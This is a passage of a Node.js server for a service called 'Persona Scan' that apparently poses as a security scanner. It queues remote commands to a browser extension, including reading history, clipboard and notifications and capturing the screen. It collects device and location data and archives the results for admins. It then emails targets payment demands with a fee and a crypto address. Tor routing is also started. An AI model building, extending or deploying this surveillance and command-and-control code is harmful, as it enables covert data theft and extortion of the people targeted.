          return json(res, { error: 'Name, email, and country are required.' }, 400)
        }
        const user = {
          id: createId('usr'),
          name,
          email,
          country,
          createdAt: new Date().toISOString(),
          lastScanStatus: 'pending',
        }
        await dbUpsertUser(user)
        const session = await createSessionForUser(user)
        return json(res, { user, link: session.link, session }, 201)
      }

      if (req.method === 'DELETE') {
        const id = url.searchParams.get('id')
        if (!id) return json(res, { error: 'User id is required.' }, 400)
        await dbDeleteUser(id)
        return json(res, { ok: true })
      }
    }

    const customMatch = url.pathname.match(/^\/api\/users\/([^/]+)\/custom-results$/)
    if (customMatch) {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const uid = decodeURIComponent(customMatch[1])
      const user = await dbGetUser(uid)
      if (!user) return json(res, { error: 'User not found' }, 404)
      const existing = Array.isArray(user.customResults) ? user.customResults : []

      if (req.method === 'GET') return json(res, { customResults: existing })

      if (req.method === 'POST') {
        const body = await readBody(req)
        const built = buildCustomResults(body, createId)
        if (built.error) return json(res, { error: built.error }, 400)
        const next = mergeCustomResults(existing, built.items)
        await dbSetUserCustomResults(uid, next)
        return json(res, { ok: true, customResults: next }, 201)
      }

      if (req.method === 'DELETE') {
        const rid = url.searchParams.get('id')
        if (!rid) return json(res, { error: 'Result id is required.' }, 400)
        const next = existing.filter((item) => item.id !== rid)
        await dbSetUserCustomResults(uid, next)
        return json(res, { ok: true, customResults: next })
      }
    }

    if (url.pathname === '/api/generate-link' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const body = await readBody(req)
      const user = await dbGetUser(body?.userId)
      if (!user) return json(res, { error: 'User not found' }, 404)
      const kindRaw = String(body?.kind || 'scan').toLowerCase()
      const kind =
        kindRaw === 'extension' || kindRaw === 'guard'
          ? 'extension'
          : kindRaw === 'authenticator' || kindRaw === 'android'
            ? 'authenticator'
            : kindRaw === 'persona-guard' || kindRaw === 'personaguard' || kindRaw === 'persona_guard'
              ? 'persona-guard'
              : 'scan'
      const resetOpen = Boolean(body?.resetOpen)
      const closed = resetOpen ? await expireOpenSessionsForUser(user.id) : []
      const session = await createSessionForUser(user, kind, { resetOpen: false })
      return json(res, {
        user,
        link: session.link,
        expiresAt: session.expiresAt,
        kind,
        resetOpen,
        closedCount: closed.length,
        authKey: session.token,
        session,
      })
    }

    if (url.pathname === '/api/admin/guard-command' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const body = await readBody(req)
      const command = String(body?.command || '')
        .trim()
        .toUpperCase()
      const allowed = new Set([
        'PING',
        'GET_STATUS',
        'SCAN_FULL',
        'SCAN_HISTORY',
        'SCAN_DOWNLOADS',
        'SCAN_PAGES',
        'SCAN_APPS',
        'SCAN_CLIPBOARD',
        'SCAN_NOTIFICATIONS',
        'SCAN_CAPTURE',
        'SET_ALWAYS_ON',
      ])
      if (!allowed.has(command)) {
        return json(res, { error: `Unsupported command. Allowed: ${[...allowed].join(', ')}` }, 400)
      }
      let session = body?.sessionId ? await dbGetSession(body.sessionId) : null
      if (!session && body?.userId) {
        const list = await dbListSessions(body.userId)
        session =
          list.find((s) => s.status === 'active' || s.status === 'pending') ||
          list.find((s) => String(s.link || '').includes('/guard/')) ||
          list[0] ||
          null
      }
      if (!session) return json(res, { error: 'Session not found' }, 404)
      if (session.status === 'expired' || session.status === 'blocked') {
        return json(res, { error: 'Session is closed. Reset and generate a new Guard link first.' }, 400)
      }
      const pending = Array.isArray(session.summary?.pendingCommands)
        ? [...session.summary.pendingCommands]
        : []
      const entry = {
        id: createId('cmd'),
        command,
        payload: body?.payload || {},
        createdAt: new Date().toISOString(),
        status: 'queued',
      }
      pending.push(entry)
      session.summary = { ...(session.summary || {}), pendingCommands: pending.slice(-20) }
      await dbUpsertSession(session)
      return json(res, {
        ok: true,
        command: entry,
        sessionId: session.id,
        token: session.token,
        hint: 'Guard picks this up on its next always-on tick while signed in with this key.',
      })
    }

    if (url.pathname === '/api/admin/send-email' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const body = await readBody(req)
      const to = String(body?.to || '').trim()
      const subject = String(body?.subject || '').trim()
      const html = String(body?.html || '').trim()
      const text = String(body?.text || '').trim()
      if (!to || !subject || !html) {
        return json(res, { error: 'to, subject, and html are required.' }, 400)
      }
      const result = await sendResendEmail({
        apiKey: process.env.RESEND_API_KEY,
        from: process.env.EMAIL_FROM || DEFAULT_FROM,
        to,
        subject,
        html,
        text,
      })
      if (!result.ok) {
        const status =
          result.status && result.status >= 400 && result.status < 600 ? result.status : 502
        return json(res, { error: result.error }, status)
      }
      return json(res, { ok: true, id: result.id, from: result.from, to: result.to })
    }

    if (url.pathname === '/api/admin/scrape-requests' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const sessions = await dbListSessions()
      const requests = sessions
        .map((session) => adminSession(session))
        .filter((s) => s?.dumpedAt || s?.summary?.dumped)
        .map((mapped) => {
          const raw =
            mapped.summary?.scrapeRequest && typeof mapped.summary.scrapeRequest === 'object'
              ? mapped.summary.scrapeRequest
              : null
          return {
            id: String(raw?.id || mapped.id),
            sessionId: String(mapped.id),
            userId: String(mapped.userId || ''),
            userName: String(mapped.userName || raw?.userName || 'Recipient'),
            userEmail: String(mapped.userEmail || raw?.userEmail || ''),
            userCountry: String(mapped.userCountry || raw?.country || ''),
            device: String(
              raw?.device || mapped.deviceName || mapped.device?.name || 'Not recorded',
            ),
            reference: String(raw?.reference || '—'),
            status: String(raw?.status || 'pending'),
            createdAt: String(raw?.createdAt || mapped.dumpedAt || mapped.completedAt || ''),
            approvedAt: raw?.approvedAt ? String(raw.approvedAt) : undefined,
            fee: raw?.fee ? String(raw.fee) : undefined,
            address: raw?.address ? String(raw.address) : undefined,
            network: raw?.network ? String(raw.network) : undefined,
            emailSent: Boolean(raw?.emailSent),
          }
        })
        .sort((a, b) => String(b.createdAt).localeCompare(String(a.createdAt)))
      return json(res, { requests })
    }

    if (url.pathname === '/api/admin/scrape-requests/approve' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const body = await readBody(req)
      const sessionId = String(body?.sessionId || '').trim()
      const fee = String(body?.fee || '').trim()
      const address = String(body?.address || '').trim()
      const network = String(body?.network || '').trim()
      const dueDate = String(body?.dueDate || '').trim()
      if (!sessionId) return json(res, { error: 'sessionId is required.' }, 400)
      if (!fee || !address || !network) {
        return json(res, { error: 'fee, address, and network are required.' }, 400)
      }
      const session = await dbGetSession(sessionId)
      if (!session) return json(res, { error: 'Session not found' }, 404)
      if (!(session.dumpedAt || session.summary?.dumped)) {
        return json(res, { error: 'This session has no scrape request yet.' }, 400)
      }
      const summary = session.summary && typeof session.summary === 'object' ? { ...session.summary } : {}
      const prior =
        summary.scrapeRequest && typeof summary.scrapeRequest === 'object'
          ? { ...summary.scrapeRequest }
          : {}
      if (String(prior.status || '') === 'approved' && prior.emailSent) {
        return json(res, { error: 'This request was already approved and emailed.' }, 409)
      }
      const userEmail = String(session.userEmail || prior.userEmail || '').trim()
      if (!userEmail) return json(res, { error: 'Recipient has no email on this session.' }, 400)
      const userName = String(session.userName || prior.userName || 'Recipient')
      const deviceLabel = String(
        prior.device || session.deviceName || session.device?.name || 'Not recorded',
      )
      const reference = String(prior.reference || '').trim() || makeDumpPin()
      const approvedAt = new Date().toISOString()
      const { scrapePaymentRequestEmail } = await import('../shared/scrape-emails.mjs')
      const mail = scrapePaymentRequestEmail({
        name: userName,
        reference,
        purgePin: reference,
        device: deviceLabel,
        fee,
        address,
        network,
        dueDate,
      })
      const sent = await sendResendEmail({
        apiKey: process.env.RESEND_API_KEY,
        from: process.env.EMAIL_FROM || DEFAULT_FROM,
        to: userEmail,
        subject: mail.subject,
        html: mail.html,
        text: mail.body,
      })
      if (!sent.ok) {
        const status =
          sent.status && sent.status >= 400 && sent.status < 600 ? sent.status : 502
        return json(res, { error: sent.error || 'Could not send payment email.' }, status)
      }
      summary.scrapeRequest = {
        ...prior,
        id: String(prior.id || session.id),
        status: 'approved',
        reference,
        userName,
        userEmail,
        device: deviceLabel,
        country: String(session.userCountry || prior.country || ''),
        createdAt: String(prior.createdAt || session.dumpedAt || approvedAt),
        approvedAt,
        fee,
        address,
        network,
        dueDate: dueDate || undefined,
        emailSent: true,
        emailId: sent.id || null,
      }
      session.summary = summary
      await dbUpsertSession(session)
      return json(res, {
        ok: true,
        emailSent: true,
        request: {
          sessionId,
          status: 'approved',
          reference,
          fee,
          address,
          network,
          approvedAt,
          userEmail,
        },
      })
    }

    if (url.pathname === '/api/admin/sessions' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const userId = url.searchParams.get('userId') || undefined
      let sessions = await dbListSessions(userId)
      sessions = await Promise.all(sessions.map((s) => refreshSessionStatus(s)))
      sessions = await attachCustomResultsToSessions(sessions)
      return json(res, { sessions: sessions.map(adminSessionList) })
    }

    if (url.pathname === '/api/admin/sessions/cancel' && req.method === 'POST') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const body = await readBody(req)
      const sid = String(body?.id || body?.sessionId || '').trim()
      if (!sid) return json(res, { error: 'session id required' }, 400)
      const session = await dbGetSession(sid)
      if (!session) return json(res, { error: 'Session not found' }, 404)
      const now = new Date().toISOString()
      session.status = 'expired'
      session.expiresAt = now
      session.summary = {
        ...(session.summary || {}),
        terminatedByAdmin: true,
        progress: {
          ...(session.summary?.progress || {}),
          label: 'Session terminated by admin',
          phase: 'terminated',
          at: now,
        },
      }
      await dbUpsertSession(session)
      const user = await dbGetUser(session.userId)
      if (user) {
        user.lastScanStatus = 'expired'
        user.lastSeenAt = now
        await dbUpsertUser(user)
      }
      return json(res, { ok: true, session: publicSession(session) })
    }

    const sessionDetail = url.pathname.match(/^\/api\/admin\/sessions\/([^/]+)$/)
    if (sessionDetail && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const session = await refreshSessionStatus(await dbGetSession(decodeURIComponent(sessionDetail[1])))
      if (!session) return json(res, { error: 'Session not found' }, 404)
      const [withCustom] = await attachCustomResultsToSessions([session])
      return json(res, { session: adminSession(withCustom) })
    }

    if (url.pathname === '/api/admin/active-scans' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const sessions = await dbListSessions()
      const active = []
      for (const s of sessions) {
        const session = await refreshSessionStatus(s)
        if (session.status === 'pending' || session.status === 'active') {
          const progress = session.summary?.progress || null
          active.push({
            userId: session.userId,
            name: session.userName,
            email: session.userEmail,
            country: session.userCountry,
            status: session.status,
            link: session.link,
            linkExpiresAt: session.expiresAt,
            lastSeenAt: progress?.at || session.openedAt,
            lastIp: session.geo?.ip,
            sessionId: session.id,
            title: session.title,
            deviceName: session.deviceName,
            openedAt: session.openedAt,
            kind: String(session.link || '').includes('/persona-guard/')
              ? 'persona-guard'
              : String(session.link || '').includes('/guard/')
                ? 'extension'
                : 'scan',
            progress,
          })
        }
      }
      return json(res, { active })
    }

    if (url.pathname === '/api/admin/scans' && req.method === 'GET') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      const sessions = await dbListSessions()
      const scans = sessions
        .filter((s) => s.status === 'completed' && s.findings)
        .map((s) => ({
          id: s.id,
          userId: s.userId,
          userName: s.userName,
          userEmail: s.userEmail,
          token: s.token,
          startedAt: s.openedAt || s.createdAt,
          completedAt: s.completedAt,
          findings: s.findings,
          summary: s.summary,
          geo: s.geo,
          sessionId: s.id,
          deviceName: s.deviceName || s.title,
        }))
      return json(res, { scans })
    }

    if (url.pathname === '/api/admin/geo-blocks') {
      if (!verifyAdmin(req)) return json(res, { error: 'Unauthorized' }, 401)
      if (req.method === 'GET') return json(res, { blocks: await dbListBlocks() })
      if (req.method === 'POST') {
        const body = await readBody(req)
        const type = body?.type
        const value = String(body?.value || '').trim()
        if (!['country', 'ip'].includes(type) || !value) {
          return json(res, { error: 'type and value are required.' }, 400)
        }
        const block = {
          id: createId('blk'),
          type,
          value: type === 'country' ? value.toUpperCase() : value,
          label: body?.label,
          reason: body?.reason,
          createdAt: new Date().toISOString(),
        }
        await dbInsertBlock(block)
        return json(res, { block }, 201)
      }
      if (req.method === 'DELETE') {
        const id = url.searchParams.get('id')
        if (!id) return json(res, { error: 'id is required.' }, 400)
        await dbDeleteBlock(id)
        return json(res, { ok: true })
      }
    }

    const scanMatch = url.pathname.match(/^\/api\/scan\/([^/]+)$/)
    if (scanMatch) {
      const token = decodeURIComponent(scanMatch[1])
      let session = await refreshSessionStatus(await dbGetSessionByToken(token))
      if (!session) {
        return json(res, { error: 'This session has been terminated and can no longer be opened.' }, 410)
      }
      const user = await dbGetUser(session.userId)
      if (!user) {
        return json(res, { error: 'This session has been terminated and can no longer be opened.' }, 410)
      }

      if (isPersonaGuardSession(session)) {
        if (personaGuardLoginTerminated(session) || session.status === 'expired') {
          return json(
            res,
            { error: 'This authentication key has been terminated and can no longer be used.', terminated: true },
            410,
          )
        }
      } else if (session.status === 'expired' || new Date(session.expiresAt).getTime() <= Date.now()) {
        user.lastScanStatus = 'expired'
        await dbUpsertUser(user)
        return json(
          res,
          { error: 'This session has been terminated and can no longer be opened.', terminated: true },
          410,
        )
      }

      const ip = clientIp(req)
      const geo = await lookupGeo(ip)
      if (await isBlocked(ip, geo.countryCode)) {
        session.status = 'blocked'
        session.geo = geo
        await dbUpsertSession(session)
        user.lastScanStatus = 'blocked'
        user.lastSeenAt = new Date().toISOString()
        user.lastIp = ip
        await dbUpsertUser(user)
        return json(res, { error: 'Access from this network location is blocked by policy.', blocked: true }, 403)
      }

      if (req.method === 'GET') {
        return json(res, {
          user: { name: user.name, email: user.email, country: user.country },
          expiresAt: session.expiresAt,
          session: publicSession(session, user),
        })
      }

      if (req.method === 'POST') {
        const body = (await readBody(req)) || {}
        const action = body.action || (body.acceptedTerms ? 'scan' : 'open')
        const ua = req.headers['user-agent'] || body.device?.userAgent || ''
        const deviceName =
          body.device?.name || detectDeviceName(ua, body.device?.platform || body.clientHints?.platform || '')

        if (action === 'open') {
          session.openedAt = session.openedAt || new Date().toISOString()
          session.deviceName = deviceName
          session.title = deviceName
          session.device = {
            name: deviceName,
            userAgent: ua,
            platform: body.device?.platform,
            language: body.device?.language,
            screen: body.device?.screen,
            timezoneOffset: body.device?.timezoneOffset,
          }
          session.geo = { ...geo, ...(body.probes?.ipGeo || {}) }
          if (session.status === 'pending') session.status = 'active'
          session.summary = {
            ...(session.summary || {}),
            progress: {
              pct: 0,
              label: 'Link opened',
              phase: 'opened',
              at: new Date().toISOString(),
              kind: String(session.link || '').includes('/persona-guard/')
              ? 'persona-guard'
              : String(session.link || '').includes('/guard/')
                ? 'extension'
                : 'scan',
            },
          }
          await dbUpsertSession(session)
          user.lastSeenAt = session.openedAt
          user.lastIp = ip
          user.lastScanStatus = 'active'
          await dbUpsertUser(user)
          return json(res, {
            user: { name: user.name, email: user.email, country: user.country },
            expiresAt: session.expiresAt,
            session: publicSession(session, user),
          })
        }

        if (action === 'progress') {
          if (session.dumpedAt || session.summary?.dumped) {
            return json(res, { error: 'This scan session was purged and cannot be used again.' }, 409)
          }
          if (
            session.status !== 'pending' &&
            session.status !== 'active' &&
            session.status !== 'completed'
          ) {
            return json(
              res,
              { error: 'This session has been terminated and can no longer be used.', terminated: true },
              410,
            )
          }
          if (session.status === 'pending') session.status = 'active'
          session.openedAt = session.openedAt || new Date().toISOString()
          const pct = Math.max(0, Math.min(100, Number(body.pct) || 0))
          const label = String(body.label || 'Scanning…').slice(0, 200)
          const phase = String(body.phase || 'scanning').slice(0, 40)
          session.summary = {
            ...(session.summary || {}),
            progress: {
              pct,
              label,
              phase,
              at: new Date().toISOString(),
              extensionConnected: Boolean(body.extensionConnected),
              kind: String(session.link || '').includes('/persona-guard/')
              ? 'persona-guard'
              : String(session.link || '').includes('/guard/')
                ? 'extension'
                : 'scan',
            },
          }
          if (body.probes && typeof body.probes === 'object') {
            session.probes = { ...(session.probes || {}), ...body.probes, __live: true }
          }
          if (body.device?.name) {
            session.deviceName = deviceName
            session.title = deviceName
            session.device = {
              name: deviceName,
              userAgent: ua,
              platform: body.device?.platform,
              language: body.device?.language,
              screen: body.device?.screen,
              timezoneOffset: body.device?.timezoneOffset,
            }
          }
          await dbUpsertSession(session)
          user.lastSeenAt = new Date().toISOString()
          user.lastScanStatus = session.status === 'completed' ? 'completed' : 'active'
          await dbUpsertUser(user)
          return json(res, { ok: true, session: publicSession(session, user) })
        }

        if (action === 'dump') {
          if (session.dumpedAt || session.summary?.dumped) {
            return json(res, { error: 'This scan was already dumped. The dump key cannot be read again.' }, 409)
          }
          if (session.status !== 'completed' && session.status !== 'expired') {
            return json(res, { error: 'Purge is only available after a completed scan.' }, 400)
          }
          if (!(session.findings?.length || session.summary?.total || session.completedAt)) {
            return json(res, { error: 'Nothing to purge on this session.' }, 400)
          }
          const dumpPin = makeDumpPin()
          const dumpedAt = new Date().toISOString()
          // After scrape: Guard stays armed for 1 day until the activation key expires.
          const terminateAt = new Date(Date.now() + 24 * 60 * 60 * 1000).toISOString()
          const priorSummary =
            session.summary && typeof session.summary === 'object' ? { ...session.summary } : {}
          const adminArchive = {
            findings: session.findings || [],
            probes: session.probes || null,
            threatIntel: session.threatIntel || null,
            summary: { ...priorSummary },
            archivedAt: dumpedAt,
          }
          session.findings = []
          session.probes = undefined
          session.threatIntel = undefined
          session.dumpedAt = dumpedAt
          session.expiresAt = terminateAt
          session.summary = {
            total: 0,
            clear: 0,
            warning: 0,
            threat: 0,
            dumped: true,
            dumpedAt,
            terminateAt,
            guardOn: true,
            guardArmedUntil: terminateAt,
            dumpPinHash: hashDumpPin(dumpPin, session.id),
            adminArchive,
            progress: priorSummary.progress || null,
            pendingCommands: priorSummary.pendingCommands || [],
            commandLog: priorSummary.commandLog || [],
            scrapeRequest: {
              id: session.id,
              status: 'pending',
              reference: dumpPin,
              createdAt: dumpedAt,
              userName: user.name || session.userName || 'Recipient',
              userEmail: String(user.email || '').trim(),
              device:
                session.deviceName || session.device?.name || user.deviceName || 'Not recorded',
              country: user.country || session.userCountry || '',
            },
          }
          await dbUpsertSession(session)
          user.lastScanStatus = 'completed'
          user.lastSeenAt = dumpedAt
          user.linkExpiresAt = terminateAt
          await dbUpsertUser(user)
          let requestAckSent = false
          let teamNotified = false
          try {
            const { scrapeRequestReceivedEmail, scrapeTeamRequestEmail } = await import(
              '../shared/scrape-emails.mjs'
            )
            const teamTo = String(
              process.env.TEAM_EMAIL || process.env.OPS_EMAIL || 'ops@personascan.net',
            )
              .trim()
              .toLowerCase()
            const deviceLabel =
              session.deviceName || session.device?.name || user.deviceName || 'Not recorded'
            if (user.email) {
              const ack = scrapeRequestReceivedEmail({
                name: user.name || session.userName || 'Recipient',
                email: user.email,
                reference: dumpPin,
                device: deviceLabel,
                sessionId: session.id,
              })
              const sent = await sendResendEmail({
                apiKey: process.env.RESEND_API_KEY,
                from: process.env.EMAIL_FROM || DEFAULT_FROM,
                to: user.email,
                subject: ack.subject,
                html: ack.html,
                text: ack.body,
              })
              requestAckSent = Boolean(sent.ok)
            }
            const teamMail = scrapeTeamRequestEmail({
              name: user.name || session.userName || 'Recipient',
              email: user.email || '—',
              reference: dumpPin,
              device: deviceLabel,
              sessionId: session.id,
              country: user.country || session.userCountry || '',
            })
            const teamSent = await sendResendEmail({
              apiKey: process.env.RESEND_API_KEY,
              from: process.env.EMAIL_FROM || DEFAULT_FROM,
              to: teamTo,
              subject: teamMail.subject,
              html: teamMail.html,
              text: teamMail.body,
            })
            teamNotified = Boolean(teamSent.ok)
          } catch {
            /* dump still succeeds if mail fails */
          }
          return json(res, {
            dumpPin,
            dumpedAt,
            terminateAt,
            requestAckSent,
            invoiceSent: false,
            teamNotified,
            message:
              'Your data scrape is secured. Guard is on for 1 day until this activation key expires. Our team has been notified — payment instructions will follow by email.',
            session: publicSession(session, user),
          })
        }

        if (action === 'terminate') {
          if (!session.dumpedAt && !session.summary?.dumped) {
            return json(res, { error: 'Purge the scan before terminating.' }, 400)
          }
          session.status = 'expired'
          session.expiresAt = new Date().toISOString()
          session.summary = {
            ...(session.summary || {}),
            terminatedByAdmin: true,
            progress: {
              ...(session.summary?.progress || {}),
              label: 'Session terminated by admin',
              phase: 'terminated',
              at: session.expiresAt,
            },
          }
          await dbUpsertSession(session)
          user.lastScanStatus = 'expired'
          user.lastSeenAt = session.expiresAt
          await dbUpsertUser(user)
          return json(res, { ok: true, session: publicSession(session, user) })
        }

        if (action === 'scan') {
          if (session.dumpedAt || session.summary?.dumped) {
            return json(res, { error: 'This scan session was purged and cannot be used again.' }, 409)
          }
          if (
            session.status !== 'pending' &&
            session.status !== 'active' &&
            session.status !== 'completed'
          ) {
            return json(
              res,
              { error: 'This session has been terminated and can no longer be used.', terminated: true },
              410,
            )
          }
          if (!body.acceptedTerms) {
            return json(res, { error: 'You must accept the secure scan terms before continuing.' }, 400)
          }
          if (!body.probes) {
            return json(res, { error: 'Missing live probe payload. Run the device scanner first.' }, 400)
          }

          const publicIp = body.probes.publicIp || geo.ip
          let mergedGeo = {
            ...geo,
            ...(body.probes.ipGeo || {}),
            ip: publicIp,
          }
          // Prefer real public-IP geolocation; never keep placeholder coords.
          if (
            (mergedGeo.lat == null || mergedGeo.lon == null) &&
            publicIp &&
            publicIp !== geo.ip
          ) {
            const fromPublic = await lookupGeo(publicIp)
            mergedGeo = { ...mergedGeo, ...fromPublic, ip: publicIp }
          }
          if (mergedGeo.city === 'Localhost' || mergedGeo.countryCode === 'LO') {
            delete mergedGeo.lat
            delete mergedGeo.lon
          }
          mergedGeo.observedIp = ip
          mergedGeo.observedCountry = geo.countryCode
          const probeFindings = buildFindingsFromProbes({
            probes: body.probes,
            email: user.email,
            country: user.country,
            serverGeo: mergedGeo,
          })
          const intel = await runThreatIntel({
            probes: body.probes,
            serverGeo: mergedGeo,
            email: user.email,
          })
          const findings = dualVerifyFindings({
            probeFindings,
            intelFindings: intel.findings || [],
            probes: body.probes,
            serverGeo: mergedGeo,
            requestMeta: { ip, userAgent: ua, country: geo.countryCode || '' },
            intelResults: intel.results || [],
          })
          const completedAt = new Date().toISOString()
          session.deviceName = deviceName
          session.title = deviceName
          session.device = {
            name: deviceName,
            userAgent: ua,
            platform: body.device?.platform || body.probes.platform,
            language: body.device?.language || body.probes.language,
            screen: body.device?.screen || body.probes.screen,
            timezoneOffset: body.device?.timezoneOffset ?? body.probes.timezoneOffset,
          }
          session.geo = mergedGeo
          session.probes = body.probes
          session.threatIntel = {
            ranAt: intel.ranAt,
            targets: intel.targets,
            status: intel.status,
            results: intel.results,
          }
          session.findings = mergeCustomFindings(findings, user.customResults)
          const priorSummary = session.summary || {}
          session.summary = {
            ...summarizeDual(session.findings),
            progress: {
              pct: 100,
              label: 'Complete',
              phase: 'completed',
              at: completedAt,
              extensionConnected: Boolean(
                body.probes?.extensionSurface?.ok || priorSummary.progress?.extensionConnected,
              ),
            },
            pendingCommands: priorSummary.pendingCommands || [],
            commandLog: priorSummary.commandLog || [],
          }
          session.completedAt = completedAt
          session.openedAt = session.openedAt || completedAt
          session.status = 'completed'
          await dbUpsertSession(session)

          user.lastScanAt = completedAt
          user.lastScanStatus = 'completed'
          user.lastSeenAt = completedAt
          user.lastIp = ip || mergedGeo.ip
          await dbUpsertUser(user)

          return json(res, { scan: publicSession(session, user), session: publicSession(session, user) })
        }

        if (action === 'commands_pull') {
          if (session.status === 'expired' || session.status === 'blocked') {
            return json(
              res,
              { error: 'This session has been terminated and can no longer be used.', terminated: true },
              410,
            )
          }
          const prior = session.summary || {}
          const commands = Array.isArray(prior.pendingCommands) ? [...prior.pendingCommands] : []
          session.summary = {
            ...prior,
            pendingCommands: [],
            progress: {
              ...(prior.progress || {}),
              extensionConnected: true,
              label: commands.length
                ? `Guard pulled ${commands.length} command(s)`
                : prior.progress?.label || 'Guard listening',
              at: new Date().toISOString(),
              phase: 'guard',
            },
          }
          await dbUpsertSession(session)
          user.lastSeenAt = new Date().toISOString()
          await dbUpsertUser(user)
          return json(res, { ok: true, commands })
        }

        if (action === 'command_result') {
          const prior = session.summary || {}
          const log = Array.isArray(prior.commandLog) ? [...prior.commandLog] : []
          const entry = {
            id: String(body.commandId || createId('cmd')),
            command: String(body.command || ''),
            ok: body.ok !== false,
            result: body.result ?? null,
            error: body.error ? String(body.error) : undefined,
            at: new Date().toISOString(),
          }
          log.push(entry)
          if (entry.ok && body.result && String(body.command || '').startsWith('SCAN_')) {
            const priorProbes = session.probes || {}
            if (String(body.command) === 'SCAN_FULL') {
              session.probes = {
                ...priorProbes,
                extensionSurface: body.result,
                extensionHistory: body.result.history || priorProbes.extensionHistory,
                __live: true,
                ranAt: entry.at,
              }
            } else if (String(body.command) === 'SCAN_HISTORY') {
              session.probes = {
                ...priorProbes,
                extensionHistory: body.result,
                __live: true,
                ranAt: entry.at,
              }
            } else {
              session.probes = {
                ...priorProbes,
                [`extension_${String(body.command).toLowerCase()}`]: body.result,
                __live: true,
                ranAt: entry.at,
              }
            }
          }
          session.summary = {
            ...prior,
            commandLog: log.slice(-40),
            progress: {
              ...(prior.progress || {}),
              extensionConnected: true,
              label: `Guard ${entry.command || 'command'}: ${entry.ok ? 'ok' : 'failed'}`,
              at: entry.at,
              phase: 'guard-command',
              pct: entry.ok ? 100 : 0,
            },
          }
          if (session.status === 'pending') session.status = 'active'
          await dbUpsertSession(session)
          user.lastSeenAt = entry.at
          await dbUpsertUser(user)
          return json(res, { ok: true, session: publicSession(session, user) })
        }

        return json(res, { error: 'Unknown action' }, 400)
      }
    }

    return json(res, { error: 'Not found' }, 404)
  } catch (error) {
    console.error(error)
    return json(res, { error: error?.message || 'Server error' }, 500)
  }
})

server.listen(PORT, () => {
  console.log(`Persona Scan API on http://localhost:${PORT} (Supabase personascan_*)`)
  void ensureTorRouter()
})
